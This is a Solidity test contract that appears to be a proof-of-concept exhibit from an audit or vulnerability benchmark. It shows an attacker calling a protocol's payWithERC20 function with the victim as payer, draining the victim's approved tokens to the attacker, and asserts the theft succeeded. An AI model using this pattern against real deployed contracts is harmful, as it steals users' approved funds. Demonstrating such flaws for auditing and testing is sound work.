// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_526_L08_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _configureProtocol();
        _fundAndApproveVictim();

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(VICTIM), victimBefore - 100e18, "victim did not lose funds");
        assertEq(mockToken.balanceOf(ATTACKER), attackerBefore + 100e18, "attacker did not gain funds");
    }

    function _configureProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAndApproveVictim() private {
        mockToken.mint(VICTIM, 100e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 100e18);
    }
}
